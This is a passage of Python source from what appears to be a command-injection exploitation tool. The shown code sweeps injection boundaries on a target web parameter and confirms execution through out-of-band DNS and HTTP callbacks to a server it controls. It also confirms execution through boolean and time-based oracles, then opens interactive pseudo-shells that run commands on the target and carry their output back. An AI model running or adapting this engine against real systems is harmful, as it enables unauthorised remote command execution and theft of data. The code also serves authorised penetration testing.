      # case the rest of the sweep is wasted requests. Checking costs nothing and never waits. Only
      # an answer nothing can improve on stops the boundary, though - a name lookup that worked
      # still leaves the HTTP clients worth a try, since they carry output back in one request.
      if winner is not None and _oob_rank(winner, payloads) == OOB_RANK_BEST:
        break
      # Where the shell chains nothing, a client of ours never runs. A name lookup can still betray
      # the point through the target's own command, but an HTTP client would only sit there waiting.
      if not checks.separator_chains(separator) and payloads.required_protocol(transport) != "dns":
        continue
      bare_prefix = prefix
      bare_suffix = suffix
      probe_whitespace = whitespace
      probe_prefix = prefix
      settings.DETECTION_PHASE = True
      settings.EXPLOITATION_PHASE = False
      i = i + 1
      if probe_prefix + separator in settings.JUNK_COMBINATION:
        probe_prefix = ""
      token, hostname = channel.new_payload()
      expression, expected, prologue = payloads.proof(transport)
      if is_eval:
        payload = payloads.decision_eval(separator, transport, hostname, expression, prologue)
      else:
        payload = payloads.decision(separator, transport, hostname, expression, prologue)
      try:
        response, vuln_parameter, payload, probe_prefix, probe_suffix = oob_inject(probe_prefix, suffix, probe_whitespace, payload, "", http_request_method, url)
      except KeyboardInterrupt:
        checks.handle_detection_interrupt(filename, url)
      except SystemExit:
        raise
      except Exception:
        continue
      fired.append((token, separator, probe_prefix, probe_suffix, probe_whitespace, bare_prefix, bare_suffix, vuln_parameter, payload, expected, transport))
      checks.injection_process(injection_type, technique, done=False, i=i, total=total)
      # The earliest combinations are the likeliest, so keep asking the server over the first few
      # rather than sitting out the poll interval and firing the rest of the sweep for nothing. An
      # interaction needs a moment to land, so one immediate poll would always be too early.
      if len(fired) <= settings.OOB_EAGER_POLLS:
        channel.poll_now()
      winner = _oob_winner(fired, channel, payloads)

  if not fired:
    return False

  # Every probe is already in flight, so one wait covers the whole sweep. A client that cannot carry
  # output is settled for only once the wait is over, in case one that can is a moment behind it -
  # unless no probe that could do better was fired at all, in which case there is nothing to wait for.
  best_reachable = OOB_RANK_BEST
  if not any(payloads.required_protocol(probe[10]) == "http" for probe in fired):
    best_reachable = OOB_RANK_LOOKUP
  deadline = time.time() + settings.OOB_TIMEOUT
  while True:
    candidate = _oob_winner(fired, channel, payloads)
    if candidate is not None and (winner is None or _oob_rank(candidate, payloads) >= _oob_rank(winner, payloads)):
      winner = candidate
    if winner is not None and _oob_rank(winner, payloads) >= best_reachable:
      break
    # Tested after the read, so what the last poll brought in is still looked at.
    if time.time() >= deadline:
      break
    # Asked for every round: the idle interval would hold the answer back for seconds after it lands.
    channel.poll_now()
    time.sleep(settings.OOB_WAIT_POLL_INTERVAL)

  if winner is None:
    return False

  token, separator, prefix, suffix, whitespace, bare_prefix, bare_suffix, vuln_parameter, payload, expected, transport = winner
  # The boundary is settled, so the clients the sweep left out are worth one request each here -
  # a single try on a boundary that works, rather than one on every boundary that might not.
  if payloads.required_protocol(transport) == "dns":
    upgrade = _oob_http_upgrade(is_eval, separator, prefix, suffix, whitespace, vuln_parameter, url, http_request_method, filename, channel, payloads)
    if upgrade is not None:
      transport, payload = upgrade
  # Named now, so the finding is announced with the channel it came back over.
  settings.OOB_TRANSPORT = transport
  # Only where they were tried: a forced transport means nothing was learnt about the others.
  tried = [] if menu.options.oob_transport else payloads.tried_http_clients()
  # The finding itself already names the channel, so which clients led to it is a debug detail.
  if settings.VERBOSITY_LEVEL != 0:
    if payloads.required_protocol(transport) == "dns":
      if tried:
        debug_msg = "None of the HTTP(S) clients tried ("
        debug_msg += ", ".join("'" + candidate + "'" for candidate in tried)
        debug_msg += ") reached the out-of-band server, so the output comes back a label at a time."
        settings.print_data_to_stdout(settings.print_bold_debug_msg(debug_msg))
    else:
      debug_msg = "The '" + transport + "' client on the target reached the out-of-band server, "
      debug_msg += "so the output of a command comes back whole."
      settings.print_data_to_stdout(settings.print_bold_debug_msg(debug_msg))

  # Re-confirm with a fresh token, against a stray interaction.
  if settings.VERBOSITY_LEVEL != 0:
    debug_msg = "Re-confirming the injection point on a fresh hostname."
    settings.print_data_to_stdout(settings.print_debug_msg(debug_msg))
  for _ in range(settings.RESULTS_BASED_VERIFY_ROUNDS):
    verify_token, verify_hostname = channel.new_payload()
    verify_expression, verify_expected, verify_prologue = payloads.proof(transport)
    if is_eval:
      verify_payload = payloads.decision_eval(separator, transport, verify_hostname, verify_expression, verify_prologue)
    else:
      verify_payload = payloads.decision(separator, transport, verify_hostname, verify_expression, verify_prologue)
    oob_inject(prefix, suffix, whitespace, verify_payload, vuln_parameter, http_request_method, url)
    if not checks.oob_proof_holds(channel.wait_for(verify_token, settings.OOB_TIMEOUT,
                                                   protocol=payloads.required_protocol(transport),
                                                   until=lambda hits: checks.oob_proof_holds(hits, verify_expected)),
                                  verify_expected):
      checks.unexploitable_point()
      return False

  checks.injection_process(injection_type, technique, done=True)
  checks.confirm_boundary(bare_prefix, bare_suffix, separator, whitespace)
  checks.identified_vulnerable_param(url, technique, injection_type, vuln_parameter, payload, http_request_method, filename, 1, checks.finding_title(separator, whitespace, bare_prefix, bare_suffix))
  session_handler.import_injection_points(url, technique, injection_type, filename, separator, True, vuln_parameter, prefix, suffix, TAG, menu.options.interpreter, payload, http_request_method, url_time_response=0, timesec=0, exec_time=0, output_length=0, is_vulnerable=settings.INJECTION_LEVEL)
  return _exploit(separator, prefix, suffix, whitespace, vuln_parameter, transport, TAG)

def _arm_web_root_probe(injector, separator, maxlen, TAG, prefix, suffix, whitespace, timesec, http_request_method, url, vuln_parameter, interpreter, filename, url_time_response, technique, OUTPUT_TEXTFILE):
  """
  Keep the command this confirmed boundary can run, for the document root to be worked back from.

  Armed by the time-based and boolean-based techniques on a Windows target, so a run that never
  reaches the results-based one still asks the target where it is. Only there: a delayed or
  character-by-character answer costs minutes on a long path, and a Unix target keeps the menu as before.
  Only where the root is not already settled or given by the user, and only once: the probe is spent
  when it is asked.
  """
  if settings.TARGET_OS != settings.OS.WINDOWS:
    return
  if settings.USER_APPLIED_WEB_ROOT or settings.WEB_ROOT_SETTLED_ONCE or settings.WEB_ROOT_PROBE is not None:
    return
  settings.WEB_ROOT_PROBE = execution.make_simple_execute_cmd(injector, separator, maxlen, TAG, prefix, suffix, whitespace, timesec, http_request_method, url, vuln_parameter, interpreter, filename, url_time_response, technique, OUTPUT_TEXTFILE)
  settings.WEB_ROOT_PROBE_TIME_RELATED = technique == settings.INJECTION_TECHNIQUE.TIME_BASED

"""
Try each boundary until one of them makes the page answer yes to a question it should, and no to one
it should not.

Two questions with known answers rather than one: a page that says yes to everything says nothing,
and a boundary that never reached a shell at all would otherwise be read as a finding.
"""
def do_boolean_based_process(url, timesec, filename, http_request_method, injection_type, technique):

  payloads = checks.boolean_based_payloads()
  settings.BOOLEAN_PRINTED_STATE = False
  from src.core.techniques.boolean_based import bb_injector as injector

  # Registered once the boundary is settled, so the routes that run commands reach this technique.
  def _exploit(separator, prefix, suffix, whitespace, vuln_parameter, TAG):
    cmd = maxlen = OUTPUT_TEXTFILE = ""
    interpreter = menu.options.interpreter
    # The oracle as this boundary just proved it, kept for when the deferred actions below read through it.
    checks.remember_oracle((url, vuln_parameter, technique, separator))
    _register_post_detection_action(lambda: enumeration.stored_session(separator, maxlen, TAG, cmd, prefix, suffix, whitespace, timesec, http_request_method, url, vuln_parameter, OUTPUT_TEXTFILE, interpreter, filename, 0, technique))
    _register_post_detection_action(lambda: file_access.stored_session(separator, maxlen, TAG, cmd, prefix, suffix, whitespace, timesec, http_request_method, url, vuln_parameter, OUTPUT_TEXTFILE, interpreter, filename, 0, technique))
    _register_post_detection_action(lambda: registry_access.stored_session(separator, maxlen, TAG, cmd, prefix, suffix, whitespace, timesec, http_request_method, url, vuln_parameter, OUTPUT_TEXTFILE, interpreter, filename, 0, technique))
    if menu.options.os_cmd:
      def _run_os_cmd():
        if settings.OS_CMD_DONE:
          return
        settings.OS_CMD_DONE = True
        enumeration.single_os_cmd_exec(separator, maxlen, TAG, menu.options.os_cmd, prefix, suffix, whitespace, timesec, http_request_method, url, vuln_parameter, OUTPUT_TEXTFILE, interpreter, filename, 0, technique)
      _register_post_detection_action(_run_os_cmd)
    boolean_based_pseudo_terminal_shell(separator, prefix, suffix, whitespace, vuln_parameter, http_request_method, url, filename, technique)
    return True

  if menu.options.eval_sink:
    prefixes, suffixes, separators = checks.eval_prefixes(), settings.EVAL_SUFFIXES, settings.EVAL_SEPARATORS
  else:
    prefixes, suffixes, separators = checks.sink_boundaries()
    separators = checks.chainable_separators(separators)
  checks.prime_whitespace_tampers()
  whitespaces = checks.whitespaces_left(technique)
  prefixes, suffixes, separators, whitespaces = _prioritize_confirmed_boundary(prefixes, suffixes, separators, whitespaces)

  TAG = ''.join(random.choice(string.ascii_uppercase) for _ in range(6))
  echo_said = []

  # One boundary, asked both ways round and then once more - which way the page answers is all this
  # technique reads, so a boundary that cannot answer both ways has not been shown to run anything.
  def _answers_both_ways(whitespace, prefix, suffix, separator, TAG):
    payload = payloads.decision(separator, TAG, len(TAG), holds=True)
    if not payload:
      return None
    vuln_parameter = ""
    page_true, code_true, vuln_parameter, prefix, suffix, reported_payload, headers_true = injector.page_of(payload, prefix, suffix, whitespace, http_request_method, url, vuln_parameter)
    page_false, code_false, vuln_parameter, prefix, suffix, _, headers_false = injector.page_of(payloads.decision(separator, TAG, len(TAG), holds=False), prefix, suffix, whitespace, http_request_method, url, vuln_parameter)
    if not checks.boolean_oracle_given():
      # A false answer that reads exactly like the page the parameter's own value returns means the
      # payload changed nothing at all, whatever the two probes look like beside each other.
      # Not asked in place of the value: there the false answer may read like that page by right.
      if not settings.BOOLEAN_PRINTED_STATE and not settings.REPLACE_VALUE and checks.comparable_page(page_false or "") == checks.comparable_page(checks.comparison_baseline(url, http_request_method)):
        return None
      """
      And a true answer that does not read like that page is the payload breaking the sink, not
      answering through it. Where it does not parse, the interpreter prints its complaint instead,
      and the false question draws another carrying different digits of this run's own - read as two
      answers, that one error confirms a boundary nothing ever ran through.

      Asked only of a payload that went in behind the parameter's own value. Standing in place of
      it, the value is not there to be rendered and the page is not meant to read like the one it
      returns: a sink replacing the whole of what it was given answered the true question with the
      empty string the payload evaluates to, which is a page of its own rather than that one - and
      the technique was refused on every boundary, including the ones that worked, while naming the
      string by hand found it at once. What a broken payload leaves is still caught below, where
      two answers that are one interpreter complaint carrying different digits are read as the one
      error they are.
      """
      if not settings.BOOLEAN_PRINTED_STATE and not settings.REPLACE_VALUE and \
         checks.comparable_page(page_true or "") != checks.comparable_page(checks.comparison_baseline(url, http_request_method)):
        return None
      """
      What the page moves on its own, measured again where the run can actually see it.

      It is looked for once when the target is first reached, from two samples of a request that
      carries none of this - no cookie, no body, nothing in the parameter. A target that only runs
      the command once it has one answers those two identically, nothing is recorded, and the
      comparison everything below is read through goes on masking nothing at all. The same question
      asked twice here is two answers that are meant to match, so whatever differs between them is
      the page's own movement - learned before two answers that are meant to differ are weighed
      against each other, rather than after a boundary has been confirmed on the strength of it.

      Held back until the two answers in hand actually differ. A pair that comes back identical has
      nothing to teach and nothing to get wrong, since the oracle reads it as no answer either way -
      but spending the one sample on it leaves the movement unmeasured for the pair that does differ,
      which is the only pair that can be taken for an answer it is not. On a target that runs the
      command only once the payload reaches it, the early pairs are the ones where it never ran, and
      what moves there - a timing the command prints, a counter - is on neither page to be found.
      """
      if not settings.DYNAMIC_MARKINGS and not settings.DYNAMIC_MARKINGS_RESAMPLED and \
         checks.comparable_page(page_true or "") != checks.comparable_page(page_false or ""):
        settings.DYNAMIC_MARKINGS_RESAMPLED = True
        page_true_again = injector.page_of(payload, prefix, suffix, whitespace, http_request_method, url, vuln_parameter)[0]
        if page_true and page_true_again:
          checks.find_dynamic_content(page_true, page_true_again)
      # These two pages are what says which answer is which, so the target teaches the oracle first.
      if not checks.calibrate_boolean_oracle(page_true, page_false, code_true, code_false):
        return None
    # Asked both ways round, because a page that says yes to anything is not answering the question.
    if checks.boolean_oracle(page_true, code_true, headers=headers_true) is not True:
      return None
    if checks.boolean_oracle(page_false, code_false, headers=headers_false) is not False:
      return None
    # A true answer that comes back blocked while the false one is served is the protection talking,
    # not the target - a real finding reproduces the page the parameter already returns.
    # Not where that page is itself served with an error status: there a blocked-looking true answer is the target's own.
    if str(code_true) in settings.WAF_BLOCK_HTTP_CODES and str(code_false).isdigit() and int(code_false) < 400 and \
       not (str(settings.ORIGINAL_CODE).isdigit() and int(settings.ORIGINAL_CODE) >= 400):
      warn_msg = "The true and false answers differ only by a blocked HTTP " + str(code_true)
      warn_msg += " against " + str(code_false) + ", which reads as a protection rather than an injection."
      settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
      return None
    # A boundary that answered both ways round is a candidate, and asking it once more is this
    # technique's own false-positive test - left unannounced, since the parameter as a whole gets
    # one such announcement of its own once every technique has had its turn.
    # Asked once more, because a page that moves on its own can answer either way by itself.
    again, _ = injector.answer(payload, prefix, suffix, whitespace, http_request_method, url, vuln_parameter)
    if again is not True:
      checks.unexploitable_point()
      return None
    """
    Both questions once more with a tag this run has not used before, one character longer.

    A page that echoes the value back in a form the filter above cannot recognise - quotes dropped, an
    expansion taken out - differs between the two questions by the text of the questions themselves
    (the length each one compares against), and a boundary confirmed on that was never run through.
    The same questions written with other digits read differently from the pages the oracle was taught
    on exactly where the page depends on the text sent, and identically where it depends on what ran.
    """
    fresh_tag = ''.join(random.choice(string.ascii_uppercase) for _ in range(len(TAG) + 1))
    fresh = []
    for holds in (True, False):
      fresh_payload = payloads.decision(separator, fresh_tag, len(fresh_tag), holds=holds)
      if not fresh_payload:
        break
      answered = injector.page_of(fresh_payload, prefix, suffix, whitespace, http_request_method, url, vuln_parameter)
      fresh.append((answered[0], answered[1], answered[-1]))
    # Only what the reworded pair gives back the same way is read from here on.
    reworded = len(fresh) < 2 or checks.answers_survive_rewording(fresh[0][0], fresh[1][0])
    for holds, (fresh_page, fresh_code, fresh_headers) in zip((True, False), fresh):
      if not reworded or checks.boolean_oracle(fresh_page, fresh_code, headers=fresh_headers) is not holds:
        # Said once for the sweep: on a page that echoes what it is given, every boundary is turned away for the same reason.
        if not echo_said:
          echo_said.append(True)
          if settings.VERBOSITY_LEVEL == 0:
            settings.print_data_to_stdout(settings.SINGLE_WHITESPACE)
          warn_msg = "The page answers the same question differently when it is written with other digits, which reads as the page repeating the question rather than a command running."
          settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
        return None
    return reported_payload, vuln_parameter, prefix, suffix

  """
  A stored finding says where the injection is, but not what this target's pages look like - and
  which way a page answers is the whole of the oracle here, calibrated against the target rather
  than carried in the session. So the stored boundary is asked again, which costs a handful of
  requests instead of the sweep, and teaches the oracle on the way.
  """
  stored_row = settings.STORED_TECHNIQUES.get(technique) if settings.LOAD_SESSION else None
  if stored_row:
    try:
      url, technique, injection_type, separator, shell, vuln_parameter, prefix, suffix, TAG, interpreter, payload, http_request_method, url_time_response, timesec, exec_time, output_length, is_vulnerable = session_handler.apply_stored_technique(stored_row, url)
      url, prefix = session_handler.reapply_testable_value(url, vuln_parameter, http_request_method, prefix)
      checks.check_for_stored_tamper(payload)
      settings.DETECTION_PHASE = True
      settings.EXPLOITATION_PHASE = False
      for printed in ((False,) if menu.options.eval_sink else (False, True)):
       settings.BOOLEAN_PRINTED_STATE = printed
       for whitespace, stored_prefix, stored_suffix, stored_separator in _boundary_combinations(whitespaces, [prefix], [suffix], [separator], grammar_separators=checks.grammar_separators()):
        confirmed = _answers_both_ways(whitespace, stored_prefix, stored_suffix, stored_separator, TAG)
        if confirmed:
          _, vuln_parameter, sent_prefix, sent_suffix = confirmed
          checks.confirm_boundary(stored_prefix, stored_suffix, stored_separator, whitespace)
          return _exploit(stored_separator, sent_prefix, sent_suffix, whitespace, vuln_parameter, TAG)
      # The stored boundary no longer answers, so this is a target that has moved rather than a
      # session to replay - it is tested again from the start, and announced as any first run is.
      settings.BOOLEAN_PRINTED_STATE = False
      settings.STORED_TECHNIQUES.pop(technique, None)
      TAG = ''.join(random.choice(string.ascii_uppercase) for _ in range(6))
    except TypeError:
      checks.error_loading_session_file()
    except session_handler.StoredWebRootConflict:
      pass

  _announce_technique(injection_type, technique)

  """
  The two ways a page can be made to carry the answer, the cheaper one first.

  A target that branches on the exit status its command left behind answers with the page it renders,
  and the payload need print nothing at all. One that prints what the command said whatever it said
  branches nowhere, and the same questions read alike - so the test is made to print a marker of its
  own, and the page carries that or it does not. The second shape is only reached where the first was
  shown to say nothing, because a target that branches is answered without adding to its output.
  """
  # An evaluation sink halts the target's own code, which shortens the page it renders whether or
  # not the target branches - so there is nothing the second shape would reach that the first cannot.
  shapes = (False,) if menu.options.eval_sink else (False, True)
  """
  Counted off the way the other techniques count theirs.

  A dot per boundary asked, across both shapes rather than restarting on the second. Reporting only
  the boundary that answered left the line holding whatever two or three dots something else had
  printed, so a sweep of a hundred questions read exactly like one that asked three - and on a
  parameter that answers none of them, that is the whole of what the line ever said.
  """
  boundaries = list(_boundary_combinations(whitespaces, prefixes, suffixes, separators, grammar_separators=checks.grammar_separators()))
  total = len(boundaries) * len(shapes)
  i = 0
  for printed in shapes:
    settings.BOOLEAN_PRINTED_STATE = printed
    for whitespace, prefix, suffix, separator in boundaries:
      i += 1
      settings.DETECTION_PHASE = True
      settings.EXPLOITATION_PHASE = False
      bare_prefix, bare_suffix = prefix, suffix
      confirmed = _answers_both_ways(whitespace, prefix, suffix, separator, TAG)
      if not confirmed:
        checks.injection_process(injection_type, technique, done=bool(i >= total), i=i, total=total)
        continue
      payload, vuln_parameter, prefix, suffix = confirmed
      checks.injection_process(injection_type, technique, done=True)
      checks.confirm_boundary(bare_prefix, bare_suffix, separator, whitespace)
      _arm_web_root_probe(injector, separator, 0, TAG, prefix, suffix, whitespace, timesec, http_request_method, url, vuln_parameter, menu.options.interpreter, filename, 0, technique, "")
      checks.identified_vulnerable_param(url, technique, injection_type, vuln_parameter, payload, http_request_method, filename, 1, checks.finding_title(separator, whitespace, bare_prefix, bare_suffix))
      session_handler.import_injection_points(url, technique, injection_type, filename, separator, True, vuln_parameter, prefix, suffix, TAG, menu.options.interpreter, payload, http_request_method, url_time_response=0, timesec=0, exec_time=0, output_length=0, is_vulnerable=settings.INJECTION_LEVEL)
      return _exploit(separator, prefix, suffix, whitespace, vuln_parameter, TAG)

  settings.BOOLEAN_PRINTED_STATE = False
  checks.injection_process(injection_type, technique, done=True)
  return False

"""
An interactive shell over the content oracle, one command at a time.
"""
def boolean_based_pseudo_terminal_shell(separator, prefix, suffix, whitespace, vuln_parameter, http_request_method, url, filename, technique):
  from src.core.techniques.boolean_based import bb_injector as injector

  # Run one command through the oracle, every time - a command the user gives is never answered out of the session.
  def execute_cmd(cmd):
    shell = injector.injection(separator, cmd, prefix, suffix, whitespace, http_request_method, url, vuln_parameter)
    logs.executed_command(filename, cmd, shell)
    # Kept only when every character was read, as the main shell does.
    if shell and not menu.options.ignore_session and not settings.INCOMPLETE_OUTPUT:
      session_handler.store_cmd(url, cmd, shell, vuln_parameter)
    return shell

  # Reached without going through pseudo_terminal_shell(), so '--proof' is told about it here too.
  proof.register(technique, vuln_parameter, http_request_method, execute_cmd)
  _register_unconfirmed_file_remover(injector, separator, "", prefix, suffix, whitespace, 0, http_request_method, url, vuln_parameter, None, filename, technique)
  return pseudo_terminal_shell_generic(url, filename, technique, False, execute_cmd, separator=separator)

"""
Send an out-of-band payload without waiting around for a response it never reads. Clients on the
target can block for a long time - 'certutil' for well over a minute - and a sweep that waited for
each of them would take hours to learn nothing.
"""
def oob_inject(prefix, suffix, whitespace, payload, vuln_parameter, http_request_method, url):
  saved_timeout, saved_keep_alive = settings.TIMEOUT, settings.KEEP_ALIVE
  settings.TIMEOUT = min(saved_timeout, settings.OOB_PROBE_TIMEOUT)
  # A pooled connection keeps the timeout it was opened with, so the shorter one would not apply
  # to any probe that reuses it.
  settings.KEEP_ALIVE = False
  stability.note_answer_not_needed(True)
  try:
    return requests.perform_injection(prefix, suffix, whitespace, payload, vuln_parameter, http_request_method, url)
  finally:
    stability.note_answer_not_needed(False)
    settings.TIMEOUT, settings.KEEP_ALIVE = saved_timeout, saved_keep_alive

"""
The first fired probe whose interaction has arrived and carries the result it was asked for.
"""
def _oob_winner(fired, channel, payloads):
  # The most useful of the confirmed ones, not the first: see _oob_rank() below.
  winner = None
  for candidate in fired:
    interactions = channel.seen(candidate[0], protocol=payloads.required_protocol(candidate[10]))
    if not checks.oob_proof_holds(interactions, candidate[9]):
      continue
    if winner is None or _oob_rank(candidate, payloads) > _oob_rank(winner, payloads):
      winner = candidate
      if _oob_rank(winner, payloads) == OOB_RANK_BEST:
        break
  return winner

"""
Ask the clients the sweep left out whether they can reach us through the boundary the name lookup
has just confirmed. The point is already found, so this is only a chance at pulling output back
whole instead of a label at a time - one request each, and a short wait for all of them together.
"""
def _oob_http_upgrade(is_eval, separator, prefix, suffix, whitespace, vuln_parameter, url, http_request_method, filename, channel, payloads):
  if menu.options.oob_transport or not settings.OOB_HEURISTIC_HTTP_SILENT:
    return None
  if settings.VERBOSITY_LEVEL != 0:
    debug_msg = "Checking which HTTP client can carry back the command output."
    settings.print_data_to_stdout(settings.print_debug_msg(debug_msg))
  fired = []
  for candidate in payloads.upgrade_candidates():
    token, hostname = channel.new_payload()
    expression, expected, prologue = payloads.proof(candidate)
    if is_eval:
      payload = payloads.decision_eval(separator, candidate, hostname, expression, prologue)
    else:
      payload = payloads.decision(separator, candidate, hostname, expression, prologue)
    try:
      # The payload that went out is the one the tamper scripts shaped, and that is the one a
      # finding has to be reported and stored with.
      _, _, payload, _, _ = oob_inject(prefix, suffix, whitespace, payload, vuln_parameter, http_request_method, url)
    except KeyboardInterrupt:
      checks.handle_detection_interrupt(filename, url)
    except SystemExit:
      raise
    except Exception:
      continue
    fired.append((token, expected, candidate, payload))
  if not fired:
    return None
  # The heuristic already suggests nothing gets out over HTTP, so this waits out the grace period
  # rather than the full timeout - the lookup is there to fall back on either way.
  deadline = time.time() + settings.OOB_HTTP_GRACE
  while True:
    for token, expected, candidate, payload in fired:
      if checks.oob_proof_holds(channel.seen(token, protocol="http"), expected):
        return candidate, payload
    if time.time() >= deadline:
      return None
    channel.poll_now()
    time.sleep(settings.OOB_WAIT_POLL_INTERVAL)

"""
Nothing beats a confirmed probe whose client can be asked for a command's output in one request.
"""
OOB_RANK_BEST = 3

"""
A confirmed probe whose client can only carry output back a label at a time.
"""
OOB_RANK_LOOKUP = 2

"""
How much use a confirmed probe is. An HTTP client carries a command's output back whole, a name
lookup carries it a label at a time, and a boundary nothing can be run through is only worth
reporting - so both kinds of client are tried before settling for the slower one.
"""
def _oob_rank(candidate, payloads):
  if not _oob_usable(candidate, payloads):
    return 1
  return OOB_RANK_BEST if payloads.required_protocol(candidate[10]) == "http" else OOB_RANK_LOOKUP

"""
Report whether a confirmed probe is one a command can be run through: the separator has to chain a
command of our own, and the client has to be able to carry its output back.
"""
def _oob_usable(candidate, payloads):
  return checks.separator_chains(candidate[1]) and payloads.supports_exfiltration(candidate[10])

"""
Open the pseudo-terminal on top of the out-of-band channel.
"""
def oob_pseudo_terminal_shell(separator, prefix, suffix, whitespace, vuln_parameter, http_request_method, url, filename, technique, transport):
  from src.core.techniques.oob import oob_injector as injector

  # Run one command over the out-of-band channel - every time, as the main shell does: a stored answer is not the command run now.
  def execute_cmd(cmd):
    shell = injector.injection(separator, cmd, prefix, suffix, whitespace, http_request_method, url, vuln_parameter, transport)
    logs.executed_command(filename, cmd, shell)
    # Kept only when every character was read, as the main shell does.
    if shell and not menu.options.ignore_session and not settings.INCOMPLETE_OUTPUT:
      session_handler.store_cmd(url, cmd, shell, vuln_parameter)
    return shell

  # Reached without going through pseudo_terminal_shell(), so '--proof' is told about it here too.
  proof.register(technique, vuln_parameter, http_request_method, execute_cmd)
  _register_unconfirmed_file_remover(injector, separator, "", prefix, suffix, whitespace, 0, http_request_method, url, vuln_parameter, None, filename, technique)
  return pseudo_terminal_shell_generic(url, filename, technique, False, execute_cmd, separator=separator)

"""
Whether threaded time-related retrieval is safe on this target, and whether the run wants it anyway -
settled once, the first time anything is actually going to be timed. Asking any earlier would put the
question to a run that ends up never measuring a delay at all.
"""
def _confirm_threaded_time_retrieval(url, http_request_method, resuming_stored):
  if not (settings.THREADS > 1 and settings.THREADED_TIME_RETRIEVAL_CHOICE is None and not resuming_stored):
    return
  serves = checks.target_serves_concurrently(url, http_request_method, settings.THREADS)
  if serves is None:
    # Nothing was seen either way, so threads are not taken on faith - one request at a time is what every reading here is calibrated for.
    warn_msg = "Whether the target serves requests concurrently could not be measured. Continuing with a single thread."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
    settings.THREADED_TIME_RETRIEVAL_CHOICE = False
  elif not serves:
    warn_msg = "The target answers one request at a time. Continuing with a single thread."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
    settings.THREADED_TIME_RETRIEVAL_CHOICE = False
  else:
    # Answered yes, the retrieval still measures whether the answers can be told apart under that
    # concurrency - which needs a payload, and so cannot be settled here.
    # Declined unless asked for: reading a delay is reading one request against the others, and
    # requests that overlap are what the reading is least able to survive.
    msg = "Multi-threading is considered unsafe for time-related data retrieval. "
    msg += "Do you want to continue using threads anyway? [y/N] "
    settings.THREADED_TIME_RETRIEVAL_CHOICE = common.read_input(msg, default="N", check_batch=True) in settings.CHOICE_YES

"""
The main Time-related exploitation process.
"""
def do_time_related_process(url, timesec, filename, http_request_method, url_time_response, injection_type, technique, tmp_path):

  resuming_stored = settings.LOAD_SESSION and technique in settings.STORED_TECHNIQUES
  # Deferred for TEMP_FILE_BASED, to the same point 'timesec' itself is - asked only once the oracle
  # this technique tries first has failed to confirm the boundary, and threading is about to mean
  # something for real.
  if technique != settings.INJECTION_TECHNIQUE.TEMP_FILE_BASED:
    _confirm_threaded_time_retrieval(url, http_request_method, resuming_stored)

  counter = 1
  no_result = True
  possibly_vulnerable = False
  false_positive_warning = False
  exec_time = 0
  # Deferred for TEMP_FILE_BASED - adjusting it here would announce a delay this technique tries
  # first to avoid needing at all. Computed once the oracle attempt below has actually failed.
  if technique == settings.INJECTION_TECHNIQUE.TIME_BASED:
    timesec = checks.time_related_timesec()

  if settings.TIME_RELATED_ATTACK is False:
    settings.TIME_RELATED_ATTACK = None

  # Check if defined "--url-reload" option.
  if menu.options.url_reload is True:
    checks.reload_url_msg(technique)

  # Check if defined "--maxlen" option.
  if menu.options.maxlen:
    settings.MAXLEN = maxlen = menu.options.maxlen

  if technique == settings.INJECTION_TECHNIQUE.TIME_BASED:
    from src.core.techniques.time_based import tb_injector as injector
    payloads = checks.time_based_payloads()
  else:
    from src.core.techniques.tempfile_based import tfb_injector as injector
    payloads = checks.tempfile_based_payloads()

  if not settings.LOAD_SESSION or technique not in settings.STORED_TECHNIQUES:
    _announce_technique(injection_type, technique)

  prefixes, suffixes, separators = checks.sink_boundaries()
  separators = checks.chainable_separators(separators)
  checks.prime_whitespace_tampers()
  whitespaces = checks.whitespaces_left(technique)

  prefixes, suffixes, separators, whitespaces = _prioritize_confirmed_boundary(prefixes, suffixes, separators, whitespaces)

  combinations = list(_boundary_combinations(whitespaces, prefixes, suffixes, separators, grammar_separators=checks.grammar_separators(), wrappers=checks.substitution_boundaries()))
  i = 0
  total = len(combinations)
  for whitespace, prefix, suffix, separator in combinations:
    bare_prefix = prefix
    bare_suffix = suffix
    # An anomaly seen on one boundary is that boundary's, not a reason to treat every later one as unsteady.
    false_positive_warning = False
    settings.DETECTION_PHASE = True
    settings.EXPLOITATION_PHASE = False
    # If a previous session is available for this specific technique.
    resumed = False
    # Whether this boundary was confirmed through the oracle instead of a delay - carried past the
    # retry loop below to the one check that decides whether the point counts as found.
    oracle_confirmed = False
    stored_row = settings.STORED_TECHNIQUES.get(technique) if settings.LOAD_SESSION else None
    if stored_row:
      try:
        url, technique, injection_type, separator, shell, vuln_parameter, prefix, suffix, TAG, interpreter, payload, http_request_method, url_time_response, timesec, exec_time, output_length, is_vulnerable = session_handler.apply_stored_technique(stored_row, url)
        url, prefix = session_handler.reapply_testable_value(url, vuln_parameter, http_request_method, prefix)
        # Re-apply the minimum safe delay to the stored session.
        if technique in (settings.INJECTION_TECHNIQUE.TIME_BASED, settings.INJECTION_TECHNIQUE.TEMP_FILE_BASED):
          timesec = max(timesec, settings.MIN_SAFE_TIMESEC)
        if technique == settings.INJECTION_TECHNIQUE.TIME_BASED:
          settings.TIME_BASED_STATE = True
        elif technique == settings.INJECTION_TECHNIQUE.TEMP_FILE_BASED:
          settings.TEMPFILE_BASED_STATE = True
          # Read again now the stored finding is applied: the directory it was found writing to is put back only here.
          tmp_path = checks.default_tmp_path()
          OUTPUT_TEXTFILE = injector.select_output_filename(technique, tmp_path, TAG, prompt=False)
        cmd = shell = output = ""
        checks.check_for_stored_tamper(payload)

        # Trust the stored session outright.
        possibly_vulnerable = True
        resumed = True
      except TypeError:
        checks.error_loading_session_file()
      except session_handler.StoredWebRootConflict:
        pass

    if not resumed:
      # Counted from the one that was set aside for it: counting from a value of its own, the first
      # combination was announced as the second, and the last closed the sweep one short of its end.
      i = i + 1
      # Retry the same separator once with a fresh TAG before moving to the next one.
      for _false_positive_retry in range(settings.FALSE_POSITIVE_RETRIES):
        # Check for bad combination of prefix and separator
        combination = prefix + separator
        if combination in settings.JUNK_COMBINATION:
          prefix = ""
        # Change TAG on every request to prevent false-positive resutls.
        TAG = ''.join(random.choice(string.ascii_uppercase) for _ in range(6))
        # Whether anything in this pass answered late, which is what a further pass could re-judge.
        answered_late = False
        # The output file for file-based injection technique.
        interpreter = menu.options.interpreter
        tag_length = len(TAG) + 4
        # A length no answer can have, which is what the control below asks about.
        control_length = int(tag_length) + 100
        OUTPUT_TEXTFILE = ""  # only used by TEMP_FILE_BASED, set just below
